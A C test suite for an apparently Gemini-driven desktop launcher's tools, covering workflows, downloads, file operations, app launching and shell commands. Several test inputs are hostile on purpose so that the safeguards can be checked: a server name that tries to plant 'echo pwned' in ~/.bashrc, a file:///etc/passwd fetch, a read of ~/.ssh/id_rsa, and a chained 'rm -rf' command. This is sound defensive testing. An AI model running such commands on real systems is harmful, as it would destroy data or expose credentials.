    check(g_key_file_load_from_file(config, path, G_KEY_FILE_NONE, NULL), "favorites are written to the Run7 settings file");
    g_auto(GStrv) ids = g_key_file_get_string_list(config, "Launcher", "Favorites", NULL, NULL);
    check(ids && g_strv_length(ids) == 3 && g_str_equal(ids[0], "workflow:Faturalar; Arşiv"),
        "the saved favorites preserve Unicode, punctuation and pin order");

    Query *landing = query_new("", NULL, NULL);
    query_add_action(landing, "Explorer action", NULL, "folder", "zip selection", false);
    query_add_favorites(landing);
    check(query_results(landing)->len == 4 && search_result_at(landing, 0)->kind == KIND_ACTION &&
        search_result_at(landing, 1)->kind == KIND_WORKFLOW && search_result_at(landing, 2)->kind == KIND_APP &&
        search_result_at(landing, 3)->kind == KIND_WORKSPACE, "empty search shows the pins after the Explorer actions");
    check(!query_toggle_pin(landing, search_result_at(landing, 0)), "transient Explorer actions cannot be pinned");
    check(query_toggle_pin(landing, search_result_at(landing, 2)) && !result_is_pinned(landing, search_result_at(landing, 2)),
        "the same shortcut removes a pin");
    settings_set("Workflow Faturalar; Arşiv", "Definition", NULL);
    Query *reopened = query_new("", NULL, NULL);
    query_add_favorites(reopened);
    const Result *remaining = search_result_at(reopened, 0);
    check(query_results(reopened)->len == 1 && remaining->kind == KIND_WORKSPACE,
        "unpinning and a missing recipe leave the valid workspace favorite");
    query_free(reopened);
    query_free(landing);
    query_free(apps);
    query_free(workflows);
    query_free(workspaces);
}

static void workflow_and_recovery(const char *home)
{
    check(match_text("system monitor", "system monitor") == 100 &&
        match_text("system monitor", "sys") == 90 &&
        match_text("system monitor", "mon") == 80 &&
        match_text("system monitor", "sm") == 70 &&
        match_text("system monitor", "mon  sys") == 75 &&
        match_text("system monitor", "on sys") == 0 &&
        match_text("system monitor", "yst") == 55 &&
        match_text("system monitor", "   ") == 0 &&
        match_text("şablon-düzenle", "düz şab") == 75,
        "word starts, initials, substrings and multiword UTF-8 queries keep their ranking");
    put(home, "workflow-in/first.txt", "first line\ngaranti numarası 544\n");
    put(home, "workflow-in/second.txt", "second line\n");
    put(home, "workflow-out/.keep", "");
    check(match_typo("ekran paylasimi", "ekrn paylasimi") && match_typo("waterfox", "waterofx") &&
        !match_typo("waterfox", "wat") && !match_typo("waterfox", "waterfox"),
        "fallback matching tolerates one missing letter or transposition");
    JsonObject *version = local_call("workflow_save", "{\"definition\":\"Sürüm | selection | workflow-out | copy\"}", NO_CARD);
    check(bool_member(version, "workflow_saved", false), "the first workflow version is saved");
    version = local_call("workflow_save", "{\"definition\":\"Sürüm | selection | workflow-out | zip belgeler.zip\"}", NO_CARD);
    check(bool_member(version, "workflow_saved", false), "editing a workflow saves a newer definition");
    version = local_call("workflow_versions", "{\"name\":\"Sürüm\"}", NO_CARD);
    check(strstr(string_member(version, "summary", ""), "| copy") != NULL, "the original definition appears in history");
    version = local_call("workflow_restore", "{\"name\":\"Sürüm\",\"version\":\"1\"}", ALLOW);
    check(t.asked && bool_member(version, "workflow_saved", false), "restoring a workflow version asks first");
    version = local_call("workflow_edit", "{\"name\":\"Sürüm\"}", NO_CARD);
    check(g_str_has_prefix(string_member(version, "input", ""), "save workflow Sürüm | selection") &&
        g_str_has_suffix(string_member(version, "input", ""), "| copy"), "editing prefills the restored definition");
    settings_set("Gemini", "ApiKey", "not-for-backup");
    JsonObject *backup = local_call("settings_export", "{\"path\":\"run7-backup.conf\"}", NO_CARD);
    g_autofree char *backup_data = NULL;
    g_autofree char *backup_path = at(home, "run7-backup.conf");
    check(!has_error(backup) && g_file_get_contents(backup_path, &backup_data, NULL, NULL) &&
        strstr(backup_data, "[Workflow Sürüm]") && !strstr(backup_data, "not-for-backup"), "backup includes workflows and omits API keys");
    settings_set("Workflow Sürüm", "Definition", "changed");
    backup = local_call("settings_import", "{\"path\":\"run7-backup.conf\"}", ALLOW);
    g_autofree char *restored = settings_get("Workflow Sürüm", "Definition");
    check(t.asked && !has_error(backup) && g_str_has_suffix(restored ? restored : "", "| copy"), "backup import previews and restores the definition");
    g_autofree char *still_private = settings_get("Gemini", "ApiKey");
    check(g_strcmp0(still_private, "not-for-backup") == 0, "restoring portable settings preserves the API key");
    settings_set("Gemini", "ApiKey", NULL);
    g_autoptr(LocalAction) search = local_action_parse("Son 30 gündeki PDF’lerde “garanti” ara");
    check(search && g_str_equal(search->tool, "find_content") && bool_member(search->args, "pdf_only", false) &&
        g_str_equal(string_member(search->args, "query", ""), "garanti"), "the recent PDF search understands quoted Turkish phrases");
    g_autoptr(LocalAction) contents = local_action_parse("İçerikte ara garanti | ~/İstanbul");
    g_autoptr(LocalAction) recipe = local_action_parse("İş akışı kaydet Deneme | seçim | ~ | kopyala");
    check(contents && recipe && g_str_equal(contents->tool, "find_content") && g_str_equal(recipe->tool, "workflow_save") &&
        g_str_equal(string_member(contents->args, "folder", ""), "~/İstanbul"),
        "Turkish capital İ starts a command without changing its path arguments");
    JsonObject *o = local_call("find_content", "{\"query\":\"GARANTI\",\"folder\":\"workflow-in\"}", NO_CARD);
    JsonArray *docs = array_member(o, "documents");
    JsonObject *doc = object_at(docs, 0);
    check(docs && json_array_get_length(docs) == 1 && int_member(doc, "position", 0) == 2 &&
        strstr(string_member(doc, "snippet", ""), "garanti"), "content search returns the text line and matching excerpt");

    o = local_call("clipboard_link", "{\"clipboard\":\"https://example.org/doc?utm_source=ad&lang=tr&id=2#one\"}", NO_CARD);
    check(g_str_equal(string_member(o, "clipboard_result", ""), "https://example.org/doc?lang=tr&id=2#one"),
        "clipboard link cleaning preserves other parameters and the fragment");
    o = local_call("clipboard_csv", "{\"clipboard\":\"a\\tb\\n1\\t\\\"iki\\tüç\\\"\\n\"}", NO_CARD);
    check(g_str_equal(string_member(o, "clipboard_result", ""), "\"a\",\"b\"\n\"1\",\"iki\tüç\"\n"),
        "clipboard CSV preserves tabs inside quoted spreadsheet cells");
    o = local_call("clipboard_json", "{\"clipboard\":\"{\\\"a\\\":1}\"}", NO_CARD);
    check(strstr(string_member(o, "clipboard_result", ""), "\n") != NULL, "clipboard JSON is formatted locally");
    o = local_call("clipboard_note", "{\"clipboard\":\"My note\",\"name\":\"note.txt\",\"folder\":\"workflow-out\"}", ALLOW);
    check(t.asked && !has_error(o) && holds(home, "workflow-out/note.txt", "My note"),
        "saving clipboard text previews and creates a note");

    g_autofree char *pdfunite = g_find_program_in_path("pdfunite");
    if (pdfunite)
    {
        put(home, "Downloads/.keep", "");
        g_autofree char *first = at(home, "Downloads/a.pdf");
        g_autofree char *second = at(home, "Downloads/b.pdf");
        draw_fixture(first, true);
        draw_fixture(second, true);
        o = local_call("find_content", "{\"query\":\"RUN7\",\"folder\":\"Downloads\",\"pdf_only\":true}", NO_CARD);
        docs = array_member(o, "documents");
        doc = object_at(docs, 0);
        check(docs && json_array_get_length(docs) == 2 && bool_member(doc, "pdf", false) &&
            int_member(doc, "position", 0) == 1 && strstr(string_member(doc, "snippet", ""), "RUN7"),
            "search uses the PDF text layer and reports the matching page");
        o = local_call("workflow_save", "{\"definition\":\"Belgeler | pdf 30 RUN7 | workflow-out | birleştir Paket.pdf | aç\"}", NO_CARD);
        check(bool_member(o, "workflow_saved", false) && !t.asked, "a workflow with a PDF selector is saved");
        o = local_call("workflow_run", "{\"name\":\"belgeler\"}", ALLOW);
        const char *output = string_member(o, "output", "");
        check(t.asked && !has_error(o) && int_member(o, "completed", 0) == 2 &&
            g_str_has_suffix(output, "/Paket.pdf") && g_file_test(output, G_FILE_TEST_IS_REGULAR) &&
            bool_member(o, "open_result", false) && g_file_test(first, G_FILE_TEST_IS_REGULAR),
            "a saved workflow previews, copies, combines and publishes dated PDF files");
    }

    put(home, "job-input/first.txt", "first");
    put(home, "job-input/second.txt", "second");
    put(home, "job-output/payload", "first");
    g_autofree char *folder = at(home, "job-output");
    g_autofree char *payload = at(home, "job-output/payload");
    g_autofree char *target = at(home, "job-output/first.txt");
    g_autoptr(GPtrArray) sources = g_ptr_array_new_with_free_func(g_free);
    g_ptr_array_add(sources, at(home, "job-input/first.txt"));
    g_ptr_array_add(sources, at(home, "job-input/second.txt"));
    g_autoptr(JsonObject) job = job_plan("copy", folder, NULL, 0, sources, NULL, NULL);
    bool intent = job && job_checkpoint(job, 0, payload, target) && g_rename(payload, target) == 0;
    check(intent, "a file copy writes its intent before publishing an output");
    if (intent)
    {
        g_autofree char *id = g_strdup(string_member(job, "id", ""));
        g_clear_pointer(&job, json_object_unref);
        job = job_lookup(id);
        check(job && job_done(job, 0) && !job_done(job, 1), "a reopened job recognizes a committed file after an interruption");
        g_autofree char *args = g_strdup_printf("{\"job_id\":\"%s\"}", id);
        o = local_call("resume_job", args, ALLOW);
        check(t.asked && int_member(o, "job_done", 0) == 2 && int_member(o, "transferred", 0) == 1 &&
            holds(home, "job-output/first.txt", "first") && holds(home, "job-output/second.txt", "second") &&
            !there(home, "job-output/first (2).txt"), "resuming a saved job processes only the remaining file");
    }
    check(!declared("find_content") && !declared("workflow_run") && !declared("clipboard_note") && !declared("resume_job"),
        "clipboard, local content and saved jobs are only exposed to local actions");
}

static void download_round_trip(const char *home)
{
    check(declared("download"), "download is offered");
    guint16 port = start_server();
    check(port != 0, "the test's web server starts");
    if (!port)
        return;
    g_autofree char *base = g_strdup_printf("http://127.0.0.1:%u", port);
    g_autofree char *downloads = g_build_filename(home, "Downloads", NULL);
    // A host on this computer is fine when the user typed the address
    g_autofree char *said = g_strdup_printf("indir %s/files/report.pdf %s/moved %s/named %s/sneaky %s/ %s/missing", base, base, base, base,
                                            base, base);
    tools_user_said(said);

    JsonObject *o = download(base, "/files/report.pdf", NULL);
    g_autofree char *report = g_build_filename(downloads, "report.pdf", NULL);
    check(o && !has_error(o) && !t.asked && holds(downloads, "report.pdf", "%PDF-1.4 test")
              && strcmp(string_member(o, "saved_to", ""), report) == 0 && json_object_get_int_member(o, "bytes") == 13
              && strcmp(string_member(o, "content_type", ""), "application/pdf") == 0,
          "download saves into ~/Downloads at once, under the address's name");
    check(strstr(t.activities->str, "Downloaded ~/Downloads/report.pdf") != NULL, "and says where");

    o = download(base, "/moved", NULL);
    check(o && !has_error(o) && holds(downloads, "report (2).pdf", "%PDF-1.4 test") && holds(downloads, "report.pdf", "%PDF-1.4 test"),
          "a redirect is followed, and a name that is taken gets a number: nothing is overwritten");
    o = download(base, "/named", NULL);
    check(o && !has_error(o) && holds(downloads, "özet.txt", "summary"), "the server's name, in UTF-8, wins over the address's");
    o = download(base, "/files/report.pdf", "../rapor");
    check(o && !has_error(o) && holds(downloads, "rapor.pdf", "%PDF-1.4 test") && !there(home, "rapor.pdf"),
          "Gemini's name stays in Downloads and takes the file's ending");
    o = download(base, "/sneaky", NULL);
    check(o && !has_error(o) && holds(downloads, "bashrc", "echo pwned") && !there(home, ".bashrc"),
          "a server's name cannot leave Downloads or hide");
    o = download(base, "/", NULL);
    check(o && !has_error(o) && holds(downloads, "download.html", "<html></html>"), "a page without a name is download, with its type's ending");
    o = download(base, "/missing", NULL);
    check(has_error(o) && strstr(string_member(o, "error", ""), "404") && !t.asked && strstr(t.activities->str, "Could not download"),
          "a failed download says why");
    check(!leftovers(downloads), "and no download leaves Run7's folders behind");

    o = call("download", "{\"url\": \"file:///etc/passwd\"}", NO_CARD);
    check(has_error(o) && !t.asked, "only http and https are downloaded");
    tools_forget();
    o = download(base, "/files/report.pdf", NULL);
    check(has_error(o) && !t.asked && !holds(downloads, "report (3).pdf", "%PDF-1.4 test"),
          "a host on this computer that the user did not type is refused, without a card");
}

static bool make_zip(const char *home, const char *zip, const char *const *members)
{
    GPtrArray *argv = g_ptr_array_new();
    g_ptr_array_add(argv, "bsdtar");
    g_ptr_array_add(argv, "-a");
    g_ptr_array_add(argv, "-cf");
    g_ptr_array_add(argv, (char *)zip);
    for (; *members; ++members)
        g_ptr_array_add(argv, (char *)*members);
    g_ptr_array_add(argv, NULL);
    int status = -1;
    bool ok = g_spawn_sync(home, (char **)argv->pdata, NULL, G_SPAWN_SEARCH_PATH, NULL, NULL, NULL, NULL, &status, NULL);
    g_ptr_array_free(argv, TRUE);
    return ok && g_spawn_check_wait_status(status, NULL);
}

static int finish_tests(const char *home)
{
    g_clear_pointer(&t.result, json_object_unref);
    g_autofree char *remove = g_strdup_printf("rm -rf -- '%s'", home);
    if (g_str_has_prefix(home, g_get_tmp_dir()) && strstr(home, "run7-tools-"))
        g_spawn_command_line_sync(remove, NULL, NULL, NULL, NULL);
    printf("%d of %d passed\n", total - failed, total);
    return failed ? 1 : 0;
}

int main(int argc, char **argv)
{
    g_autofree char *home = g_dir_make_tmp("run7-tools-XXXXXX", NULL);
    g_setenv("HOME", home, TRUE);
    g_unsetenv("XDG_DATA_HOME");
    g_autofree char *test_programs = at(home, "test-programs");
    g_autofree char *test_path = g_strconcat(test_programs, ":", g_getenv("PATH") ?: "/usr/bin", NULL);
    g_setenv("PATH", test_path, TRUE);
    g_autofree char *state_dir = g_build_filename(home, ".local", "state", NULL);
    g_setenv("XDG_STATE_HOME", state_dir, TRUE);
    g_autofree char *config_dir = at(home, ".config");
    g_setenv("XDG_CONFIG_HOME", config_dir, TRUE);
    g_setenv("LC_ALL", "C.UTF-8", TRUE);
    // A Flatpak app's exported launcher, as Flatpak puts it into XDG_DATA_DIRS
    g_autofree char *exports = g_build_filename(home, "fp/flatpak/exports/share", NULL);
    g_autofree char *data_dirs = g_strconcat(exports, ":/usr/local/share:/usr/share", NULL);
    g_setenv("XDG_DATA_DIRS", data_dirs, TRUE);
    // The optional MPRIS round trip supplies its own bus. Ordinary tests
    // have no media player or KWin and must stay off the user's session bus.
    bool mpris_mock = g_getenv("RUN7_MPRIS_MOCK") != NULL;
    bool runner_mock = argc == 2 && g_str_equal(argv[1], "--runner-test");
    if (runner_mock)
        g_setenv("XDG_DATA_DIRS", exports, TRUE);
    else if (!mpris_mock)
        g_test_dbus_unset();
    t.loop = g_main_loop_new(NULL, FALSE);
    if (runner_mock)
    {
        runner_search(home);
        return finish_tests(home);
    }
    t.activities = g_string_new(NULL);
    t.sources = g_string_new(NULL);
    t.research = g_string_new(NULL);
    tools_init(&Handler, NULL);
    local_actions(home);

    put(home, "notes.txt", "hello\n");
    put(home, "Documents/report.txt", "report\n");
    put(home, ".ssh/id_rsa", "PRIVATE\n");
    put(home, "pack/a.txt", "a\n");
    put(home, "pack/b.txt", "b\n");
    put(home, "single.txt", "one\n");
    // Installed programs of the test's own, before anything reads them
    put(home, ".local/share/applications/run7-fake-viewer.desktop",
        "[Desktop Entry]\nType=Application\nName=Fakeview Picture Viewer\nGenericName=Image Viewer\nComment=Shows pictures\n"
        "Categories=Graphics;Viewer;\nMimeType=image/png;image/jpeg;\nExec=fakeview %U\nIcon=fakeview\n");
    put(home, ".local/share/applications/run7-fake-tune.desktop",
        "[Desktop Entry]\nType=Application\nName=Fake Tune\nComment=Plays music\nCategories=AudioVideo;Audio;\n"
        "MimeType=audio/mpeg;\nExec=faketune %f\n");
    put(home, ".local/share/applications/run7-fake-term.desktop",
        "[Desktop Entry]\nType=Application\nName=Fake Terminal\nCategories=System;TerminalEmulator;\nExec=faketerm\n");
    put(home, ".local/share/applications/run7-fake-py.desktop",
        "[Desktop Entry]\nType=Application\nName=Fake Python Shell\nExec=python3.13 %f\n");
    put(home, ".local/share/applications/run7-fake-waterfox.desktop",
        "[Desktop Entry]\nType=Application\nName=Test Waterfox\nMimeType=x-scheme-handler/https;\nExec=/usr/bin/true %U\n");
    put(home, ".config/mimeapps.list", "[Default Applications]\nx-scheme-handler/https=run7-fake-waterfox.desktop;\n");
    put(home, ".waterfox/profiles.ini", "[InstallTest]\nDefault=release\n");
    put(home, ".waterfox/release/extensions.json",
        "{\"addons\":[{\"type\":\"extension\",\"defaultLocale\":{\"name\":\"Test Tabs\"},\"version\":\"2.1\",\"active\":true},"
        "{\"type\":\"extension\",\"defaultLocale\":{\"name\":\"Off\"},\"version\":\"1\",\"active\":false},"
        "{\"type\":\"extension\",\"defaultLocale\":{\"name\":\"Internal\"},\"hidden\":true}]}");
    put(home, "fp/flatpak/exports/share/applications/org.run7.FakeFlat.desktop",
        "[Desktop Entry]\nType=Application\nName=Fake Flat\nExec=flatpak run org.run7.FakeFlat\n");
    launcher_favorites(home);
    put(home, "run-me.sh", "#!/bin/sh\necho hi\n");
    g_autofree char *script = at(home, "run-me.sh");
    g_chmod(script, 0755);

    check(declared("browser"), "browser is offered");
    JsonObject *o = call("browser", "{\"action\":\"extensions\",\"query\":\"privacy & tabs\"}", NO_CARD);
    check(o && !has_error(o) && !t.asked && !bool_member(o, "open_requested", true)
              && strcmp(string_member(o, "store_url", ""), "https://addons.mozilla.org/firefox/search/?q=privacy%20%26%20tabs") == 0,
          "extension research selects the official store and escapes the query without opening it");
    tools_forget();
    o = call("browser", "{\"action\":\"extensions\",\"query\":\"tabs\",\"open\":true}", NO_CARD);
    check(o && !has_error(o) && !t.asked && bool_member(o, "open_requested", false), "the requested store search opens in the browser");
    o = call("browser", "{\"action\":\"installed\"}", NO_CARD);
    JsonArray *installed = array_member(o, "extensions");
    check(o && !has_error(o) && installed && json_array_get_length(installed) == 2
              && g_str_equal(string_member(object_at(installed, 0), "name", ""), "Test Tabs")
              && bool_member(object_at(installed, 0), "active", false)
              && !bool_member(object_at(installed, 1), "active", true),
          "browser inventory reports enabled and disabled user extensions");

    check(declared("create_files"), "create_files is offered");
    put(home, "batch/sa.txt", "keep me");
    o = call("create_files", "{\"name\":\"sa.txt\",\"count\":52,\"folder\":\"batch\",\"preview\":true}", NO_CARD);
    check(o && !has_error(o) && json_object_get_int_member(o, "available") == 52
              && g_strcmp0(string_member(o, "last_name", ""), "sa (53).txt") == 0 && !there(home, "batch/sa (2).txt"),
          "preview reports actual free names without writing files");
    o = call("create_files", "{\"name\":\"sa.txt\",\"count\":52,\"folder\":\"batch\"}", CANCEL);
    check(has_error(o) && t.asked && strstr(t.title, "52") && strstr(t.detail, "batch") && !there(home, "batch/sa (2).txt"),
          "declining the batch preview leaves the folder unchanged");
    o = call("create_files", "{\"name\":\"sa.txt\",\"count\":52,\"folder\":\"batch\"}", ALLOW);
    check(o && !has_error(o) && t.asked && json_object_get_int_member(o, "created") == 52
              && json_object_get_int_member(o, "existing_names_skipped") == 1
              && holds(home, "batch/sa.txt", "keep me") && holds(home, "batch/sa (2).txt", "")
              && holds(home, "batch/sa (53).txt", "") && !there(home, "batch/sa (54).txt"),
          "one batch creates exactly 52 files and preserves an existing name");
    o = call("create_files", "{\"name\":\"invalid.txt\",\"count\":3.5}", NO_CARD);
    check(has_error(o) && !there(home, "invalid.txt"), "a fractional count makes no files");
    o = call("create_files", "{\"name\":\"../invalid.txt\",\"folder\":\"batch\"}", NO_CARD);
    check(has_error(o) && !there(home, "invalid.txt"), "a name cannot escape the destination");
    o = call("create_files", "{\"name\":\"sa.txt\",\"contents\":\"new note\\n\",\"folder\":\"batch\"}", NO_CARD);
    check(o && !has_error(o) && holds(home, "batch/sa.txt", "keep me") && holds(home, "batch/sa (54).txt", "new note\n"),
          "text is written under a new name and the existing file is preserved");
    o = call("create_files", "{\"name\":\"Notes\",\"kind\":\"folder\",\"count\":2,\"folder\":\"batch\"}", ALLOW);
    check(o && !has_error(o) && json_object_get_int_member(o, "created") == 2
              && there(home, "batch/Notes") && there(home, "batch/Notes (2)"),
          "the batch tool creates directories");
    o = call("create_files", "{\"name\":\"n.txt\",\"count\":3,\"folder\":\"batch\",\"into\":\"Sub\",\"preview\":true}", NO_CARD);
    check(o && !has_error(o) && json_object_get_int_member(o, "available") == 3 && !there(home, "batch/Sub"),
          "a preview into a new subfolder counts a fresh folder and creates nothing");
    o = call("create_files", "{\"name\":\"n.txt\",\"count\":3,\"folder\":\"batch\",\"into\":\"Sub\"}", ALLOW);
    check(o && !has_error(o) && json_object_get_int_member(o, "created") == 3 &&
              there(home, "batch/Sub/n.txt") && there(home, "batch/Sub/n (3).txt") && !there(home, "batch/n.txt"),
          "files are created inside the named subfolder");

    put(home, "scan/sub/Özet.PDF", "report");
    put(home, "scan/large.bin", "The largest test fixture");
    o = call("find_files", "{\"query\":\"*.pdf\",\"folder\":\"scan\"}", NO_CARD);
    check(o && !has_error(o) && json_object_get_int_member(o, "matches") == 1
              && g_str_has_suffix(string_member(object_at(array_member(o, "results"), 0), "path", ""), "/scan/sub/Özet.PDF"),
          "recursive search finds a case-insensitive glob");
    o = call("find_files", "{\"mode\":\"largest\",\"folder\":\"scan\"}", NO_CARD);
    check(o && !has_error(o) && g_str_has_suffix(string_member(object_at(array_member(o, "results"), 0), "path", ""), "/scan/large.bin"),
          "largest files come first");

    o = call("transfer_files", "{\"action\":\"copy\",\"paths\":[\"pack\"],\"destination\":\"batch\"}", NO_CARD);
    check(o && !has_error(o) && !t.asked && json_object_get_int_member(o, "transferred") == 1
              && holds(home, "pack/a.txt", "a\n") && holds(home, "batch/pack/a.txt", "a\n"),
          "a folder copy preserves the whole tree and its source");
    o = call("transfer_files", "{\"action\":\"move\",\"paths\":[\"scan/large.bin\"],\"destination\":\"batch\"}", CANCEL);
    check(has_error(o) && t.asked && there(home, "scan/large.bin") && !there(home, "batch/large.bin"),
          "declining a move keeps the source");
    o = call("transfer_files", "{\"action\":\"move\",\"paths\":[\"scan/large.bin\"],\"destination\":\"batch\"}", ALLOW);
    check(o && !has_error(o) && json_object_get_int_member(o, "transferred") == 1
              && !there(home, "scan/large.bin") && there(home, "batch/large.bin"),
          "confirming a move places the file in the destination");
    o = call("file_history", "{}", NO_CARD);
    check(o && g_strcmp0(string_member(object_at(array_member(o, "operations"), 0), "action", ""), "move") == 0,
          "file history records the actual completed move");
    put(home, "scan/large.bin", "new file at original path");
    o = call("undo_files", "{}", ALLOW);
    check(o && json_object_get_int_member(o, "skipped") == 1 && there(home, "batch/large.bin")
              && holds(home, "scan/large.bin", "new file at original path"),
          "undo preserves a destination that became occupied");
    g_autofree char *original = g_build_filename(home, "scan", "large.bin", NULL);
    g_unlink(original);
    o = call("undo_files", "{}", ALLOW);
    check(o && json_object_get_int_member(o, "undone") == 1 && !there(home, "batch/large.bin")
              && holds(home, "scan/large.bin", "The largest test fixture"),
          "undo restores a file to its original path");
    o = call("create_files", "{\"name\":\"undo.txt\",\"count\":2,\"folder\":\"batch\"}", ALLOW);
    check(o && json_object_get_int_member(o, "undoable_items") == 2, "created files enter the undo history");
    put(home, "batch/undo.txt", "edited after creation");
    o = call("undo_files", "{}", ALLOW);
    check(o && json_object_get_int_member(o, "undone") == 1 && json_object_get_int_member(o, "skipped") == 1
              && holds(home, "batch/undo.txt", "edited after creation") && !there(home, "batch/undo (2).txt"),
          "undo trashes an unchanged file and preserves an edited one");
    o = call("transfer_files", "{\"action\":\"move\",\"paths\":[\"scan/large.bin\"],\"destination\":\"batch\"}", ALLOW);
    check(o && json_object_get_int_member(o, "transferred") == 1, "the restored file can be moved again");
    o = call("transfer_files", "{\"action\":\"rename\",\"paths\":[\"batch/large.bin\"],\"name\":\"sa.txt\"}", ALLOW);
    check(o && json_object_get_int_member(o, "failed") == 1 && there(home, "batch/large.bin") && holds(home, "batch/sa.txt", "keep me"),
          "rename preserves both items when the destination is taken");
    o = call("zip_files", "{\"paths\":[\"pack/a.txt\",\"pack/b.txt\"],\"name\":\"Files\",\"destination\":\"batch\"}", NO_CARD);
    check(o && !has_error(o) && !t.asked && json_object_get_int_member(o, "items") == 2 && there(home, "batch/Files.zip"),
          "a selection is compressed into a new ZIP archive");
    tools_forget();

    // run_command: a safe command runs at once, in the home folder
    o = call("run_command", "{\"command\": \"echo made > made.txt && cat made.txt\"}", NO_CARD);
    check(!t.asked && o && json_object_get_int_member(o, "exit_code") == 0 && there(home, "made.txt"), "a safe command runs at once");
    check(strstr(t.activities->str, "Ran: echo made") != NULL, "a safe command shows what ran");

    // A recursive delete asks on a red card; cancelled, nothing runs. The
    // folder does not exist, so the command would harm nothing had it run
    o = call("run_command", "{\"command\": \"rm -rf ./no-such-folder-run7 ; touch ran.txt\"}", CANCEL);
    check(t.asked && t.level == DANGER_SEVERE && has_error(o) && !there(home, "ran.txt"), "rm -rf is red and cancelling runs nothing");
    check(t.warning && strstr(t.warning, "Deletes folders and everything in them"), "the red card says why");
    check(t.detail && strstr(t.detail, "~ $ rm -rf"), "the card shows where the command runs");

    // Deleting a file asks on a yellow card; allowed, it runs
    o = call("run_command", "{\"command\": \"rm single.txt\"}", ALLOW);
    check(t.asked && t.level == DANGER_DELETE && !there(home, "single.txt"), "rm of a file asks, then runs");
    check(o && !json_object_has_member(o, "not_there"), "a file that was there is not said to be missing");
    put(home, "single.txt", "one\n");

    // A deletion of what is not there still asks, but the card and the result say so
    o = call("run_command", "{\"command\": \"rm -rf ~/.local/share/no-such-app-run7 ~/no-such-app-run7\"}", ALLOW);
    check(t.asked && strstr(t.warning, "Not there now, so nothing to delete: ~/.local/share/no-such-app-run7, ~/no-such-app-run7"),
          "the card says what is not there");
    check(o && json_object_get_int_member(o, "exit_code") == 0 && strstr(string_member(o, "not_there", ""), "~/no-such-app-run7")
              && strstr(string_member(o, "not_there", ""), "nothing was deleted"),
          "and the result tells Gemini nothing was deleted there");

    // A command run as administrator says so
    o = call("run_command", "{\"command\": \"pkexec true\"}", CANCEL);
    check(t.asked && strstr(t.title, "administrator") != NULL, "pkexec asks as administrator");

    // read_file: at once, but never a key
    o = call("read_file", "{\"path\": \"notes.txt\"}", NO_CARD);
    check(o && !t.asked && strcmp(string_member(o, "content", ""), "hello\n") == 0, "read_file reads at once");
    o = call("read_file", "{\"path\": \"~/.ssh/id_rsa\"}", NO_CARD);
    check(has_error(o) && !t.asked, "read_file refuses a key");

    // list_folder
    o = call("list_folder", "{}", NO_CARD);
    check(o && !has_error(o) && json_object_get_int_member(o, "total") >= 4, "list_folder lists the home folder");
    o = call("list_folder", "{\"path\": \".ssh\"}", NO_CARD);
    check(has_error(o), "list_folder refuses ~/.ssh");

    // list_apps and the prompt's list know the installed programs
    o = call("list_apps", "{\"query\": \"image viewer\"}", NO_CARD);
    JsonObject *app = object_at(array_member(o, "apps"), 0);
    check(app && strcmp(string_member(app, "id", ""), "run7-fake-viewer") == 0, "list_apps finds a program by what it is");
    check(app && strcmp(string_member(app, "exec", ""), "fakeview %U") == 0 && strstr(string_member(app, "categories", ""), "Viewer")
              && strcmp(string_at(array_member(app, "opens"), 0, ""), "image/png") == 0,
          "with its command, categories and file types");
    o = call("list_apps", "{}", NO_CARD);
    check(o && json_array_get_length(array_member(o, "apps")) >= 2 && json_object_get_int_member(o, "installed") >= 2,
          "list_apps without a query lists them all");
    o = call("list_apps", "{\"query\": \"zzqqxx-nothing\"}", NO_CARD);
    check(o && !has_error(o) && json_array_get_length(array_member(o, "apps")) == 0, "list_apps says when nothing matches");
    g_autofree char *prompt = tools_apps_prompt();
    check(strstr(prompt, "Fakeview Picture Viewer (run7-fake-viewer)") && strstr(prompt, "Fake Tune (run7-fake-tune)"),
          "the prompt lists the installed programs");

    // launch_app: the program and its files go to the handler, which would start them
    launched.count = 0;
    o = call("launch_app", "{\"app\": \"fakeview\"}", NO_CARD);
    check(o && !has_error(o) && launched.count == 1 && g_str_has_suffix(launched.file, "/run7-fake-viewer.desktop") && !*launched.uris,
          "launch_app starts a program by name");
    check(strstr(t.activities->str, "Started Fakeview Picture Viewer") != NULL, "and says so");
    g_autofree char *notes_uri = g_strconcat("file://", home, "/notes.txt", NULL);
    o = call("launch_app", "{\"app\": \"run7-fake-tune\", \"files\": [\"notes.txt\", \"https://kde.org/\"]}", ALLOW);
    check(o && !has_error(o) && launched.count == 2 && g_str_has_suffix(launched.file, "/run7-fake-tune.desktop")
              && g_str_has_prefix(launched.uris, notes_uri) && strstr(launched.uris, "\nhttps://kde.org/"),
          "launch_app passes files as URIs, relative to the folder the user is in");
    check(t.asked && strstr(t.warning, "read files") && !strstr(t.detail, "notes.txt"),
          "an address the user did not type asks first, once local data was read; a plain file does not");
    check(strstr(t.activities->str, "Opened notes.txt, https://kde.org/ in Fake Tune") != NULL, "and says what opened in what");
    o = call("launch_app", "{\"app\": \"Fake Tune\", \"files\": \"~/Documents/report.txt\"}", NO_CARD);
    check(o && !has_error(o) && launched.count == 3 && strstr(launched.uris, "/Documents/report.txt"), "one file may come as a string");
    o = call("launch_app", "{\"app\": \"fakeview\", \"files\": [\"run-me.sh\"]}", CANCEL);
    check(t.asked && t.level == DANGER_NONE && strstr(t.warning, "program or script") && strstr(t.detail, "run-me.sh") && has_error(o)
              && launched.count == 3,
          "a script among the files asks on a yellow card; cancelled, nothing starts");
    o = call("launch_app", "{\"app\": \"fakeview\", \"files\": [\"no-such-file.png\"]}", NO_CARD);
    check(has_error(o) && launched.count == 3, "launch_app refuses a file that is not there");
    o = call("launch_app", "{\"app\": \"run7-fake-term\", \"files\": [\"notes.txt\"]}", CANCEL);
    check(t.asked && strstr(t.warning, "run what it opens") && strstr(t.detail, "notes.txt") && launched.count == 3,
          "any file given to a terminal asks first");
    o = call("launch_app", "{\"app\": \"Fake Python Shell\", \"files\": [\"notes.txt\"]}", CANCEL);
    check(t.asked && strstr(t.warning, "run what it opens") && launched.count == 3, "and to an interpreter, a version of it too");
    o = call("launch_app", "{\"app\": \"run7-fake-term\"}", NO_CARD);
    check(o && !has_error(o) && launched.count == 4, "a terminal by itself starts at once");
    o = call("launch_app", "{\"app\": \"lays\"}", NO_CARD);
    check(has_error(o) && launched.count == 4, "a word only inside a description starts nothing");
    o = call("launch_app", "{\"app\": \"zzqqxx-nothing\"}", NO_CARD);
    check(has_error(o) && strstr(string_member(o, "error", ""), "list_apps"), "an app that is not installed points to list_apps");

    // media and windows: wrong arguments, and no player or window here
    o = call("media", "{\"action\": \"dance\"}", NO_CARD);
